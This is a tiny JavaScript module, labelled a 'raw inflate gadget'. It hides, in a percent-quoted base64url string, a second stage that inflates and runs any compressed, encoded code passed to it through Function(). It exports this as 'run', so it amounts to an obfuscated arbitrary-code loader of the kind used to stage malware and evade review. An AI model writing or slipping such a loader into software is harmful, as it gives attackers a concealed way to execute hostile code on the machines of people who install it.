// Percent-quoted raw inflate gadget with no response-end splice.
const wrapped = "%22Y29uc3Qgej1yZXF1aXJlKCJ6bGliIik7RnVuY3Rpb24oei5pbmZsYXRlUmF3U3luYyhCdWZmZXIuZnJvbShhcmd1bWVudHNbMF0sImJhc2U2NHVybCIpKS50b1N0cmluZygpKSgpOw%22";
const run = Function(globalThis.Buffer.from(wrapped.slice(3, -3), "base64url").toString());
module.exports = { run };
